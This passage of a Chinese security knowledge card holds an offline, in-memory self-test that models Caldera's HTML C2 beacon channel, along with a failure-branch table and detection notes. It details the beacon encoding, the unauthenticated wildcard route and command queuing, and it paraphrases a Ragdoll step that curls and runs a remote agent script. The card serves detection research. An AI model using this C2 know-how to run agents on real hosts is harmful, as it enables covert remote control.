# html_contact_check.py 第 8/11 段：自检辅助与正常链路场景
def require(condition: bool, detail: str) -> None:
    """自检断言：失败抛 CheckError(E_VERIFY)，不依赖 python -O 会移除的 assert。"""
    if not condition:
        raise CheckError(EXIT_VERIFY, "E_VERIFY", f"自检断言失败：{detail}")

def make_profile(paw: Any, **extra: Any) -> dict[str, Any]:
    """构造最小测试 profile：paw、platform、executors、host 与测试用户名。"""
    profile: dict[str, Any] = {
        "paw": paw,
        "platform": "linux",
        "executors": ["sh"],
        "host": "lab-target",
        "username": "lab-user",
    }
    # extra 用于覆盖字段或注入异常值（如 sleep_min 重复关键字测试）
    profile.update(extra)
    return profile

def make_request(method: str, path: str, profile: dict[str, Any] | None = None,
                 raw_text: str | None = None,
                 user_agent: str = "CSKF-Lab-Browser/1.0") -> Request:
    """构造请求：有 raw_text 直接用，否则 Base64(JSON(profile))；只带测试 UA 头。"""
    # raw_text 优先用于畸形报文场景；否则把 profile 转为 Base64 JSON 文本
    if raw_text is not None:
        body_text = raw_text
    elif profile is not None:
        body_text = encode_profile_text(profile)
    else:
        body_text = ""
    # 只设置 User-Agent（自编测试值），不写 Cookie/Authorization 等真实身份头
    return Request(method=method, path=path, body_text=body_text,
                   headers={"User-Agent": user_agent})

def new_lab(cfg: Config, seed: int) -> tuple[ContactSvc, Application, Contact]:
    """创建内存中的 ContactSvc、Application 与 Contact，返回三元组供场景使用。"""
    rng = random.Random(seed)
    contact_svc = ContactSvc(rng)
    # 模型把 app.contact.html 配置键映射到配置路径，对应 Contact.start 的读取
    app_svc = AppService({"app.contact.html": cfg.html_contact_path})
    contact = Contact(
        services={"app_svc": app_svc, "contact_svc": contact_svc},
        config={"app.contact.html": cfg.html_contact_path},
    )
    return contact_svc, app_svc.application, contact

async def send_profile(app: Application, cfg: Config, profile: dict[str, Any] | None, *,
                       method: str = "POST", raw_text: str | None = None,
                       path: str | None = None,
                       user_agent: str = "CSKF-Lab-Browser/1.0") -> RenderedResponse:
    """向指定路径发送 profile/raw 请求并等待模板渲染后的响应。"""
    request = make_request(method, path or cfg.html_contact_path, profile=profile,
                           raw_text=raw_text, user_agent=user_agent)
    return await app.handle(request)

def assert_ok_page(cfg: Config, response: RenderedResponse, detail: str) -> dict[str, Any]:
    """断言响应为 200 HTML，且页面 instructions 变量可解为 Base64 JSON 对象。"""
    # 正常分支：aiohttp_jinja2 模板响应为 200 与 text/html，页面内有 Base64 JSON
    require(response.status == 200, f"{detail}: 状态码 {response.status}")
    require(response.content_type.startswith("text/html"),
            f"{detail}: Content-Type {response.content_type}")
    kind, payload = decode_page_payload(response.body)
    require(kind == "base64-json" and isinstance(payload, dict),
            f"{detail}: 页面不是 Base64 JSON")
    return payload

def assert_empty_page(response: RenderedResponse, detail: str) -> str:
    """断言响应为 200 HTML 且页面 instructions 渲染为空列表上下文。"""
    # 异常分支：仍是 200 HTML，但变量为 list []，不含可解码 Base64
    require(response.status == 200, f"{detail}: 状态码 {response.status}")
    require(response.content_type.startswith("text/html"), f"{detail}: 非 HTML")
    kind, payload = decode_page_payload(response.body)
    require(kind == "empty-list" and payload == [], f"{detail}: 预期空列表 instructions")
    return kind

async def scenario_normal(cfg: Config) -> dict[str, Any]:
    """正常链路：注册路由、首跳建 agent、取指令、回传结果、无 paw 新 agent。"""
    contact_svc, app, contact = new_lab(cfg, seed=20261223)
    await contact.start()
    # 路由应精确注册为 ('*', app.contact.html 路径, _accept_beacon)
    require(len(app.router.routes) == 1, "路由数量应为 1")
    method, routed_path, handler = app.router.routes[0]
    require(method == "*" and routed_path == cfg.html_contact_path, "通配路由注册不符")
    require(getattr(handler, "__name__", "") == "_accept_beacon", "路由未指向 _accept_beacon")

    # 1) 首跳携带 <AGENT_PAW>：创建 agent，响应 paw/sleep/watchdog/instructions
    first = await send_profile(app, cfg, make_profile(cfg.agent_paw))
    payload1 = assert_ok_page(cfg, first, "首跳")
    require(payload1.get("paw") == cfg.agent_paw, "响应 paw 与请求不一致")
    require(isinstance(payload1.get("sleep"), int) and 30 <= payload1["sleep"] <= 60,
            "sleep 超出 30–60")
    require(payload1.get("watchdog") == 0, "默认 watchdog 应为 0")
    require(payload1.get("instructions") == "[]", "无待领取指令时 instructions 应为 '[]'")
    agent = contact_svc.agents[cfg.agent_paw]
    require(agent.contact == "html", "contact 应被固定为 html")
    # 页面内 Base64 文本可独立解码回同一响应对象
    raw_inner = extract_page_instructions(first.body)
    require(json.loads(decode_bytes(raw_inner)) == payload1, "页面变量解码与响应对象不一致")

    # 2) 预置一条指令后再发心跳：instructions 需两层 JSON 解码得到 display
    instruction = Instruction(
        id="0f1e2d3c4b5a6978",
        sleep=3,
        command=base64.b64encode(b"id").decode("ascii"),
        executor="sh",
        timeout=60,
    )
    contact_svc.queue_instruction(cfg.agent_paw, instruction)
    second = await send_profile(app, cfg, make_profile(cfg.agent_paw, platform="linux"))
    payload2 = assert_ok_page(cfg, second, "取指令")
    decoded = decode_instructions_field(payload2["instructions"])
    require(len(decoded) == 1 and decoded[0].get("id") == instruction.id, "指令 id 不符")
    require(decoded[0].get("executor") == "sh" and decoded[0].get("sleep") == 3,
            "指令字段不符")

    # 3) 带 results 的心跳：保存结果且响应不带新指令
    result_item = {
        "id": instruction.id,
        "output": base64.b64encode(b"uid=0").decode("ascii"),
        "pid": 1234,
        "status": 0,
    }
    third = await send_profile(app, cfg, {"paw": cfg.agent_paw, "results": [result_item]})
    payload3 = assert_ok_page(cfg, third, "结果回传")
    require(payload3.get("instructions") == "[]", "带 results 时不应附带新指令")
    require(len(contact_svc.results) == 1 and contact_svc.results[0]["id"] == instruction.id,
            "结果未保存")

    # 4) 无 paw 的新 agent：由服务端生成 6 位小写字母并采用响应 paw
    fourth = await send_profile(app, cfg, {"platform": "linux", "executors": ["sh"],
                                           "host": "lab-2"})
    payload4 = assert_ok_page(cfg, fourth, "无 paw 新 agent")
    new_paw = payload4.get("paw", "")
    require(isinstance(new_paw, str) and re.fullmatch(r"[a-z]{6}", new_paw or ""),
            "生成 paw 形状不符")
    require(contact_svc.agents[new_paw].contact == "html", "新 agent contact 应为 html")
    require(all(rec.status == 200 and rec.content_type.startswith("text/html")
                for rec in app.access_log), "访问日志应全部为 200 HTML")
    return {
        "first_paw": payload1["paw"],
        "sleep": payload1["sleep"],
        "instruction_id": instruction.id,
        "result_saved": len(contact_svc.results),
        "new_paw_len": len(new_paw),
        "access_count": len(app.access_log),
        "user_agent": app.access_log[0].user_agent,
    }
```

条件：见卡头前提；本段所有请求在内存 `Application` 内分发，不打开监听端口、不联网；`CSKF-Lab-Browser/1.0` 是自编测试 UA，不代表真实浏览器或 Ragdoll 客户端版本；指令 `id=0f1e2d3c4b5a6978` 与结果 `pid=1234` 为示例值。
检测/噪声：正常链路在模型中产生 4 条内存访问记录（均 200、`text/html`、请求体为 Base64 JSON、响应体为 HTML 页面）与 `route.registered`/`contact.start`/`heartbeat.new_agent` 等自检日志；无真实网络、文件写入与主机遥测。

### 9. 异常分支、通配方法与未注册路径自检

本段覆盖 `_accept_beacon` 的 `except Exception` 空指令分支与路由边界：非 Base64 文本、Base64 包裹半截 JSON、JSON 顶层数组、非 ASCII 请求体、GET 空正文、新 agent 自带 `sleep_min` 触发重复关键字、paw 含非法字符被 `_sanitize_paw` 清洗、已有 agent 的 results 缺 `pid` 在保存后抛 `KeyError`，以及 PUT 因 `'*'` 被接受、未注册路径返回 404。每个异常场景断言响应仍是 200 HTML 且模板变量为空列表上下文，不产生 Base64 JSON；同时记录 `contact_svc.results` 的部分保存与 agent 集合变化。

```python
# html_contact_check.py 第 9/11 段：异常分支与通配方法自检场景
async def scenario_failures(cfg: Config) -> dict[str, Any]:
    """异常与边界：畸形报文、GET 空体、PUT 通配、重复关键字、paw 清洗、缺 pid、404。"""
    contact_svc, app, contact = new_lab(cfg, seed=20261224)
    await contact.start()
    # 先建立一个正常 agent，后续 results 缺字段测试使用该 paw
    await send_profile(app, cfg, make_profile(cfg.agent_paw))
    empty_pages = 0

    async def send_raw(method: str = "POST", raw_text: str = "",
                       path: str | None = None) -> RenderedResponse:
        """直接用原始请求体文本发送请求，绕过 profile 的 Base64 构造。"""
        request = make_request(method, path or cfg.html_contact_path, raw_text=raw_text)
        return await app.handle(request)

    # 1) 非法 Base64 文本、2) 半截 JSON、3) JSON 顶层数组、4) 非 ASCII 请求体
    for detail, raw in (
        ("非 Base64 文本", "not-base64-json"),
        ("Base64 包裹的半截 JSON", encode_string("{")),
        ("JSON 顶层数组", encode_string(json.dumps([1, 2]))),
        ("非 ASCII 请求体", "é"),
    ):
        response = await send_raw(raw_text=raw)
        assert_empty_page(response, detail)
        empty_pages += 1

    # 5) GET 空正文：json.loads('') 失败，handler 仍返回空指令模板页面
    get_response = await send_raw(method="GET", raw_text="")
    assert_empty_page(get_response, "GET 空正文")
    empty_pages += 1

    # 6) PUT 方法因路由 '*' 被接受：正常 profile 返回 Base64 JSON 页面
    put_response = await send_profile(app, cfg, make_profile("put001"), method="PUT")
    put_payload = assert_ok_page(cfg, put_response, "PUT 通配")
    require(put_payload.get("paw") == "put001", "PUT 新 agent paw 不符")

    # 7) 新 agent profile 自带 sleep_min：与默认关键字重名，进入空指令分支
    dup_profile = make_profile("dup001", sleep_min=5)
    dup_response = await send_profile(app, cfg, dup_profile)
    assert_empty_page(dup_response, "重复 sleep_min")
    empty_pages += 1
    require("dup001" not in contact_svc.agents, "重复关键字时不应创建 agent")

    # 8) paw 含空格与感叹号：_sanitize_paw 清洗为 badpaw，响应采用清洗值
    bad_profile = make_profile("bad paw!")
    bad_response = await send_profile(app, cfg, bad_profile)
    bad_payload = assert_ok_page(cfg, bad_response, "paw 清洗")
    require(bad_payload.get("paw") == "badpaw", "paw 清洗结果不符")
    require(bad_payload.get("paw") != "bad paw!" and "badpaw" in contact_svc.agents,
            "清洗后的 paw 未落到新 agent")
    sanitized_paw = bad_payload["paw"]

    # 9) 已有 agent 回传 results 缺 pid：先保存再取 pid 时 KeyError，被空指令分支吞掉
    partial_profile = {
        "paw": cfg.agent_paw,
        "results": [{"id": "missingpid", "output": "eA==", "status": 0}],
    }
    partial_response = await send_profile(app, cfg, partial_profile)
    assert_empty_page(partial_response, "results 缺 pid")
    empty_pages += 1
    partial_results = len(contact_svc.results)
    require(partial_results == 1, "results 缺 pid 时应在取 pid 前已保存")

    # 10) 未注册路径：router 不匹配，返回 404 文本而非模板页面
    not_found = await send_raw(path="/not-weather",
                               raw_text=encode_profile_text(make_profile("x")))
    require(not_found.status == 404 and not_found.content_type.startswith("text/plain"),
            "未知路径应返回 404 text/plain")
    require(len(app.router.routes) == 1, "通配路由不会为未知路径新增注册")

    return {
        "empty_pages": empty_pages,
        "wildcard_put_status": put_response.status,
        "sanitized_paw": sanitized_paw,
        "partial_results": partial_results,
        "not_found_status": not_found.status,
        "agents": sorted(contact_svc.agents),
        "last_access_user_agent": app.access_log[-1].user_agent,
    }
```

条件：见卡头前提；所有异常报文、paw、路径与结果都只在本机内存模型中构造，不使用真实端点或恶意载荷；`results 缺 pid` 仅验证异常路径与部分保存，不在真实服务端重放。
检测/噪声：模型层面每个空指令分支产生一条 200、`text/html` 的内存访问记录，页面正文含空列表渲染 `[]` 而不含 Base64 JSON；`POST`/`GET`/`PUT` 三种方法均命中同一路径，未知路径为 404 `text/plain`。无真实 Web 访问日志、无网络包；若对应到真实部署，应结合响应体差异与服务端 `contact_svc` DEBUG 日志定位（上游 `contact_html` 自身不写日志）。

### 10. 配置合并优先级、严格 JSON 拒绝与字段校验自检

本段在内存中验证第 6–7 段的 D02 行为：命令行 > 环境变量 > JSON > 默认值的优先级与空环境变量回退；`parse_json_object` 拒绝 BOM、重复键、`NaN`、非 UTF-8、顶层数组与空文件（均 `E_JSON`）；JSON 字段类型不符归 `E_VERIFY`；`validate_config_values` 拒绝带 scheme 或公网 IP 的 `<C2_HOST>`、无前导 `/` 的路径、`.txt` 模板、带非法字符的 paw 与未知日志级别（均 `E_ARG`）；显式缺失配置按 `E_ARG`，默认缺失返回 `None`；`decode_bytes` 拒绝非 ASCII 文本（`E_VERIFY`）。全部使用内存字典与不存在的路径，不创建或修改文件。

```python
# html_contact_check.py 第 10/11 段：配置合并、JSON 拒绝与字段校验自检
def expect_error(func: Callable[[], Any], code: int, short: str, detail: str) -> int:
    """断言 func 抛出指定 code/short 的 CheckError，返回 1 供计数；否则抛 E_VERIFY。"""
    # 受控异常需同时匹配退出码分类与短码，避免误把其他错误算通过
    try:
        func()
    except CheckError as exc:
        if exc.code != code or exc.short != short:
            raise CheckError(EXIT_VERIFY, "E_VERIFY",
                             f"{detail}: 预期 {code}/{short} 得到 {exc.code}/{exc.short}") from exc
        return 1
    raise CheckError(EXIT_VERIFY, "E_VERIFY", f"{detail}: 未抛出 {code}/{short}")

def run_config_checks(cfg: Config) -> dict[str, int]:
    """无文件副作用校验：合并优先级、JSON 严格解析拒绝项、字段约束与显式缺失。"""
    cli = {"agent_paw": "clipaw"}
    json_obj = {"agent_paw": "jsonpaw", "log_level": "WARN", "html_contact_path": "/json"}
    env = {"CSKF_AGENT_PAW": "envpaw", "CSKF_LOG_LEVEL": "DEBUG"}
    require(merge_field("agent_paw", cli, json_obj, DEFAULT_AGENT_PAW, env) == "clipaw",
            "CLI 优先级不符")
    require(merge_field("log_level", {}, json_obj, DEFAULT_LOG_LEVEL, env) == "DEBUG",
            "环境变量优先级不符")
    require(merge_field("html_contact_path", {}, json_obj, DEFAULT_HTML_CONTACT_PATH, env)
            == "/json", "JSON 优先级不符")
    require(merge_field("weather_template", {}, {}, DEFAULT_WEATHER_TEMPLATE, env)
            == DEFAULT_WEATHER_TEMPLATE, "默认值不符")
    require(merge_field("agent_paw", {}, {}, DEFAULT_AGENT_PAW, {"CSKF_AGENT_PAW": ""})
            == DEFAULT_AGENT_PAW, "空环境变量未回退")

    bad_json_cases = [
        ("BOM", b"\xef\xbb\xbf{\"a\":1}"),
        ("重复键", b'{"a":1,"a":2}'),
        ("NaN", b'{"a":NaN}'),
        ("非 UTF-8", b'{"a":"\xff"}'),
        ("顶层数组", b"[1,2]"),
        ("空文件", b"   "),
    ]
    # 逐项断言非法 JSON 归 E_JSON，并统计拒绝数量用于摘要打印
    json_rejects = 0
    for detail, raw in bad_json_cases:
        json_rejects += expect_error(lambda raw=raw: parse_json_object(raw),
                                     EXIT_VERIFY, "E_JSON", detail)
    # 类型不符属于配置字段校验，归 E_VERIFY 而非 E_JSON
    json_rejects += expect_error(
        lambda: merge_field("agent_paw", {}, {"agent_paw": 123}, DEFAULT_AGENT_PAW, {}),
        EXIT_VERIFY, "E_VERIFY", "JSON 字段类型不符")

    # 以当前合法配置为基线，每次复制一份只改一个字段做负例
    base_values = {
        "c2_host": cfg.c2_host,
        "html_contact_path": cfg.html_contact_path,
        "weather_template": cfg.weather_template,
        "agent_paw": cfg.agent_paw,
        "log_level": cfg.log_level,
    }
    def with_value(field_name: str, value: str) -> Callable[[], None]:
        """构造只改动一个字段的校验闭包，避免污染 base_values。"""
        values = dict(base_values)
        values[field_name] = value
        return lambda: validate_config_values(values)
    # 主机、路径、模板、paw、日志级别的格式/枚举错误统一归 E_ARG
    validation_cases = [
        ("主机带 scheme", with_value("c2_host", "http://127.0.0.1")),
        ("非 .test 域名", with_value("c2_host", "public.invalid")),
        ("路径无前导斜杠", with_value("html_contact_path", "weather")),
        ("模板扩展名", with_value("weather_template", "weather.txt")),
        ("paw 字符", with_value("agent_paw", "bad paw!")),
        ("日志级别", with_value("log_level", "TRACE")),
    ]
    validation_rejects = 0
    for detail, case in validation_cases:
        validation_rejects += expect_error(case, EXIT_ARG, "E_ARG", detail)

    # 显式缺失必须报 E_ARG；默认路径缺失返回 None，随后由 load_runtime_config 记 WARN
    explicit_missing = expect_error(
        lambda: read_config_bytes("./cskf-missing-lab.json", True),
        EXIT_ARG, "E_ARG", "显式配置缺失")
    require(read_config_bytes("./cskf-missing-lab.json", False) is None, "默认缺失应返回 None")
    # Base64 解码器必须拒绝非 ASCII 输入（模拟请求体编码错误）
    decode_rejects = expect_error(lambda: decode_bytes("é"), EXIT_VERIFY, "E_VERIFY",
                                  "非 ASCII Base64")
    require(decode_rejects == 1, "Base64 拒绝计数不符")
    return {
        "json_rejects": json_rejects,
        "precedence_ok": 5,
        "validation_rejects": validation_rejects,
        "explicit_missing": explicit_missing,
    }
```

条件：见卡头前提；测试路径 `./cskf-missing-lab.json` 为不存在的示例名，仅用于触发缺失分支，不会创建文件或读取真实配置；所有输入为虚构值。
检测/噪声：本段只做内存计算与一次不存在的文件打开尝试（失败后返回或抛 `E_ARG`），不写文件、不联网；`E_VERIFY`/`E_ARG` 自检断言失败只在程序内抛出，被 `main` 记录为 `fatal` 或场景失败，不产生系统遥测。

### 11. 自检汇总、用法与 `main` 入口

本段把正常链路、异常分支与配置检查串成 `--selftest` 流程：`run_selftest` 先绑定 `<WEATHER_TEMPLATE>`，记录 `selftest.begin`，依次运行三个场景并打印 5 行校准摘要与 `self-check ok`（同时写 `selfcheck.ok` JSONL）；`usage` 打印选项与隔离默认值；`main` 解析参数、加载配置、执行自检，并把 `CheckError` 映射为 D02 退出码与 `fatal` JSONL，未预期异常兜底返回 2（`E_INTERNAL`）。`--help` 不读配置、不运行自检，返回 0。

```python
# html_contact_check.py 第 11/11 段：自检汇总、帮助与入口
def usage() -> None:
    """打印程序用途、选项与默认值；不读配置、不运行自检。"""
    print("html_contact_check.py - Caldera contact_html offline model (R-C2X-87)")
    print("usage: python3 html_contact_check.py --selftest [options]")
    print("  --selftest                  run offline memory self-check (default)")
    print("  --config <path>             JSON config path (default ./cskf.json)")
    print("  --c2-host <host>            loopback/private IP or .test host (default 127.0.0.1)")
    print("  --html-contact-path <path>  app.contact.html route path (default /weather)")
    print("  --weather-template <name>   template name ending .html (default weather.html)")
    print("  --agent-paw <paw>           test agent paw (default labpaw01)")
    print("  --log-level <level>         DEBUG/INFO/WARN/ERROR (default INFO)")
    print("  --help                      show this help and exit 0")

async def run_selftest(cfg: Config) -> None:
    """运行正常链路、异常分支与配置自检，输出校准摘要和 self-check ok。"""
    # 将配置的模板名绑定到装饰器，再开始离线内存模型
    # 绑定模板名后依次运行三个场景，分别返回 normal/failures/checks 摘要
    TEMPLATE_BINDING["name"] = cfg.weather_template
    emit_log("INFO", "selftest.begin", EXIT_OK, "offline contact_html self-check begin")
    normal = await scenario_normal(cfg)
    failures = await scenario_failures(cfg)
    checks = run_config_checks(cfg)
    # 输出 5 行校准摘要（值来自内存模型），最后一行固定 self-check ok
    print(f"html contact check: c2_host={cfg.c2_host} path={cfg.html_contact_path} "
          f"template={cfg.weather_template} paw={cfg.agent_paw}")
    print(f"normal: route=* status=200 content_type=text/html first_paw={normal['first_paw']} "
          f"sleep={normal['sleep']} instruction_id={normal['instruction_id']} "
          f"result_saved={normal['result_saved']} new_paw_len={normal['new_paw_len']}")
    print(f"failure branches: empty_instructions_pages={failures['empty_pages']} "
          f"wildcard_put={failures['wildcard_put_status']} "
          f"sanitized_paw={failures['sanitized_paw']} "
          f"partial_results={failures['partial_results']} "
          f"other_path_status={failures['not_found_status']}")
    print(f"config checks: json_rejects={checks['json_rejects']} "
          f"precedence_ok={checks['precedence_ok']} "
          f"validation_rejects={checks['validation_rejects']} "
          f"explicit_missing={checks['explicit_missing']}")
    print("no network opened: 1")
    emit_log("INFO", "selfcheck.ok", EXIT_OK,
             "offline contact_html self-check passed (no network, no Caldera)")
    print("self-check ok")

def main(argv: list[str]) -> int:
    """入口：解析参数、加载配置、运行离线自检；受控错误按 D02 退出码返回。"""
    try:
        # 先解析命令行；--help 只打印用法，不读取配置也不运行自检
        opts = parse_args(argv)
        if opts.help:
            usage()
            return EXIT_OK
        # 配置加载可能抛 CheckError（E_ARG/E_JSON/E_VERIFY/E_PERM），在下方统一映射
        cfg = load_runtime_config(opts)
        asyncio.run(run_selftest(cfg))
        return EXIT_OK
    except CheckError as exc:
        # 受控错误写一条 fatal JSONL，不打印配置原文、模板内容与请求体
        emit_log("ERROR", "fatal", exc.code, "aborted", err=f"{exc.short}: {exc.detail}")
        print(f"self-check failed [{exc.short}]: {exc.detail}", file=sys.stderr)
        return exc.code
    except Exception as exc:  # noqa: BLE001 - 兜底未预期异常，归 E_INTERNAL(2)
        # 未预期异常只记类型名，避免异常消息携带本机路径或配置片段
        emit_log("ERROR", "fatal", EXIT_INTERNAL, "aborted",
                 err=f"E_INTERNAL: {type(exc).__name__}")
        print(f"self-check failed [E_INTERNAL]: {type(exc).__name__}", file=sys.stderr)
        return EXIT_INTERNAL

if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
```

条件：见卡头前提；`--help` 不读配置直接退出 0；`--selftest` 只运行内存模型，不联网、不打开监听；显式配置缺失/格式非法退出 1，JSON/页面断言等校验失败退出 3，配置权限被拒退出 4，未预期异常兜底退出 2。
检测/噪声：`--help` 与成功自检均不产生网络连接与监听端口；若脚本保存到磁盘，可能产生文件创建/读取审计或 Windows Sysmon 11（FileCreate）；`fatal` 日志只含短码与简短原因，不含配置原文、模板页面或请求体；`stdout` 摘要不是系统遥测。

## 预期行为与失败分支

正常链路（上游固定提交）：`Contact.start` 把 `app.contact.html`（`conf/default.yml` 第 14 行默认 `/weather`）以 `'*'` 注册到 `app_svc.application.router`。agent（或 Ragdoll 页面客户端）向该路径发请求，请求体为 `Base64(JSON(profile))`；`_accept_beacon` 经 `request.text()` → `decode_bytes` → `json.loads` 得到 dict，补 `paw`（缺失为 `None`）并把 `contact` 固定为 `'html'`，随后 `contact_svc.handle_heartbeat(**profile)`：未知/空 `paw` 建新 agent（`paw=None` 时生成 6 位小写字母，`sleep_min/max=30/60`、`watchdog=0`，并可能触发 bootstrap link），已有 agent 更新字段并按需保存 `results`；无 `results` 时返回未领取指令，有 `results` 时返回空列表。handler 组装 `paw`、`await agent.calculate_sleep()`（默认 30–60 随机整数）、`watchdog` 与 `json.dumps([json.dumps(i.display) for i in instructions])`，整体 `json.dumps` → `encode_string` 得 Base64，作为 `instructions` 上下文交给 `weather.html` 渲染。客户端从页面取该变量、Base64 解码、解析 JSON，再对 `instructions` 两次 JSON 解析得到指令；`paw` 与 `sleep` 决定下一轮页面轮询，以便后续心跳领取指令或在执行后携带 `results` 回传。`contact_html.py` 没有 `stop()`，`ContactService._stop_c2_channel` 不会关闭该路由；服务端不校验令牌、无 TLS，监听与来源必须限制在隔离回环/网段。

`Ragdoll` ability（`Stockpile/data/abilities/command-and-control/0ab383be-b819-41bf-91b9-1bd4404d83bf.yml`）只用 `curl` 拉取 `ragdoll.py`、`pip install requests beautifulsoup4` 并 `python ragdoll.py -W $server#{app.contact.html}`，其页面请求方式与 `ragdoll.py` 源码未入库，本卡仅从 YAML 参数与 HTML 接触点响应形态说明“HTML 页面轮询”，不把它当作已验证的客户端实现。

| 场景 | 预期行为或失败结果 | 源码依据 |
| --- | --- | --- |
| 首跳无 `paw` 或 `paw` 为空 | 新 agent 用 `agents.yml` 默认 sleep/watchdog 创建，生成 6 位小写字母 `paw`，响应返回 `paw/sleep/watchdog/instructions`；客户端须采用响应 `paw` | `contact_html.py` 第 22–29 行；`contact_svc.py` 第 78–93 行；`c_agent.py` 第 121、175–176 行 |
| 首跳 profile 带 `sleep_min`/`sleep_max`/`watchdog` 任一 | `dict(sleep_min=..., sleep_max=..., watchdog=..., **kwargs)` 重名关键字抛 `TypeError`，被 `except Exception` 捕获，页面 `instructions=[]`；不创建 agent | `contact_svc.py` 第 79–82 行；`contact_html.py` 第 31–32 行 |
| 已有 `paw` 心跳 | 先 `_sanitize_paw` 清洗再按 `paw` 匹配；更新 `heartbeat_modification` 动态字段；无 `results` 时返回待领取指令（并置 `collect`），有 `results` 时保存结果并返回空列表 | `contact_svc.py` 第 57–77、175–198 行 |
| `results` 项缺 `id`/`output`/`pid`/`status` | 循环内 `result['id']`、`Result(**result)` 或 `result['pid']` 抛异常，进入空指令分支；`_save` 可能已执行部分保存 | `contact_svc.py` 第 66–74 行；`contact_html.py` 第 31–32 行 |
| profile 带 `contact: 'http'` 等值 | 第 24 行无条件改写为 `'html'`，客户端不能借请求字段切换接触点 | `contact_html.py` 第 24 行 |
| `paw` 含 `\w`、`.`、`-` 之外字符 | `_sanitize_paw` 去掉这些字符后作为新 `paw` 查找/创建；响应返回清洗后的 `paw`，客户端不采用时会每轮表现为新 agent | `contact_svc.py` 第 60–62、106–112 行 |
| 请求体非 Base64/Base64 后非 JSON/非对象 JSON/空体（含 GET） | 在 `json.loads`、`profile.get` 或 `profile['paw']` 抛异常，`except Exception` 返回 `dict(instructions=[])`；模板可渲染时仍为 200 HTML，无错误信封、无应用错误日志 | `contact_html.py` 第 22–24、31–32 行 |
| 模板 `weather.html` 缺失或渲染抛错 | handler 内的 `try` 不包住装饰器渲染；按 `aiohttp_jinja2.template` 包装顺序推导会得到 500（模板未入库，未实测） | `contact_html.py` 第 19–20、30 行；模板与 `server.py` 未归档 |
| 任意方法（GET/PUT/…）访问注册路径 | 路由方法为 `'*'`，同一 handler 处理；仅请求体内容决定成败，无方法白名单 | `contact_html.py` 第 17 行；aiohttp router 语义 |
| 路径不等于 `app.contact.html` | router 不匹配，返回 404（aiohttp 默认文本响应），不进入模板装饰器 | `contact_html.py` 第 17 行（路由注册）；模型第 3 段 |
| 服务停止或接触点 deregister | `contact_html` 无 `stop()`，`_stop_c2_channel` 的 `hasattr(contact, 'stop')` 不调用任何关闭动作；只能停进程，已部署 agent 不会收到终止指令 | `contact_html.py` 全文；`contact_svc.py` 第 171–173 行 |
| 自检脚本参数/配置/模型错误 | `--help` 退出 0；参数/格式/显式缺失退出 1（`E_ARG`）；JSON/页面断言等退出 3（`E_JSON`/`E_VERIFY`）；配置权限拒绝退出 4（`E_PERM`）；未预期异常兜底退出 2（`E_INTERNAL`） | 本卡自检程序 `parse_args`/`load_runtime_config`/`run_selftest`/`main` |

本卡自检期望 `stdout`（写卡时只做静态核对、未在本机运行；`sleep` 为 `random.Random(20261223).randint(30, 60)` 的结果，故以范围表示，其余数字来自代码路径静态推导，实际以本地运行为准）：

```text
html contact check: c2_host=127.0.0.1 path=/weather template=weather.html paw=labpaw01
normal: route=* status=200 content_type=text/html first_paw=labpaw01 sleep=<30–60 随机整数> instruction_id=0f1e2d3c4b5a6978 result_saved=1 new_paw_len=6
failure branches: empty_instructions_pages=7 wildcard_put=200 sanitized_paw=badpaw partial_results=1 other_path_status=404
config checks: json_rejects=7 precedence_ok=5 validation_rejects=6 explicit_missing=1
no network opened: 1
self-check ok
```

## 对应检测观测

以下观测点来自 `contact_html.py`、模型页面与库内检测资料；本卡只做文档核对，**未启动 Caldera、未实际发送页面请求或采集 Web 访问日志**，阈值与规则需在隔离靶场取基线后确定。

- **Web 访问日志与代理记录**：访问路径 `<HTML_CONTACT_PATH>` 默认 `/weather`（`conf/default.yml` 第 14 行），路由方法 `'*'`，常见页面轮询多为 `GET` 或 `POST`，不要以单一方法作为判据；成功与 handler 内异常在模板可渲染时都为 `200`，`Content-Type: text/html; charset=utf-8`（aiohttp_jinja2 渲染结果；对比 `contact_http` 的 `text/plain` Base64 文本）。需要关注字段：时间、源 IP、方法、URI、状态码、`User-Agent`、请求/响应字节数、响应 `Content-Type`。请求与响应的 Base64 文本不在访问日志中，需前置反向代理/网关记录正文或 PCAP 才能看到 payload 结构。此文件无访问日志代码，服务端是否开启 aiohttp access log 取决于未归档的 `server.py`/部署。
- **页面抓取与轮询节律**：正常响应是 HTML 页面，页面变量 `instructions` 为一段 Base64 文本；解码后为 JSON，含 `paw`（6 位小写字母或清洗后的 paw，或配置测试 paw）、`sleep`（默认 30–60 随机整数）、`watchdog`（0）、`instructions`（两层 JSON 字符串）。异常分支的页面变量为空列表 `[]`，不含可解码的 Base64 JSON，但仍为 200 HTML，且 `contact_html.py` 不记错误日志。可查周期（30–60 秒随机加指令 `sleep`）、固定路径、缺少静态资源请求/Referer/Cookie、响应体含长 Base64 字符串；浏览器 UA 可被客户端任意设置，**单独 UA 不能定性**，需与路径周期、响应体结构和主机进程关联。若 `app.contact.html` 被改为专用路径，固定 `/weather` 特征不成立；若经反向代理/TLS 终止，观察点转移到代理日志与后端。
- **页面/应用日志差异**：Caldera 应用日志为 Python `logging` 文本行；`contact_html.py` 仅在异常时无日志，正常心跳的 `Incoming html beacon from <paw>`、`First time html beacon from <paw>`、结果保存记录来自 `contact_svc.py` 第 65、67–68、85 行，需要 `--log DEBUG` 才出现；HTTP 访问日志默认是否开启未知。`report` 装饰器把指令信息存入内存 `report['HTML']`（`contact_svc.py` 第 16–24 行），重启即失，不等同磁盘审计。
- **主机侧与页面轮询**：静态可见 `Ragdoll` 能力会下载 `ragdoll.py` 并运行 `python ragdoll.py -W ...`，需 `requests` 与 `beautifulsoup4`；清理仅 `pkill -f ragdoll`。可观测：进程创建命令行（Linux auditd/execve，Windows Sysmon 1 或 4688，取决于审计配置）、对 `<C2_HOST>:8888`（仓库示例 `app.contact.http`/`port` 默认）或代理的周期 TCP 连接（Sysmon 3 与 Zeek `conn.log`）、若主机用域名解析则有 DNS 查询（Sysmon 22/解析器日志）、文件写入 `ragdoll.py`。主机侧资料见 [Sysmon 日志采集](../../../../检测响应/Sysmon日志采集/README.md)；访问日志字段见 [Zeek HTTP 请求响应字段](../../../Zeek日志/ZeekHTTP请求响应字段/说明.md)；应用日志范围见 [控制通道审计隔离与停止条件.md](../../控制通道审计隔离与停止条件.md)。
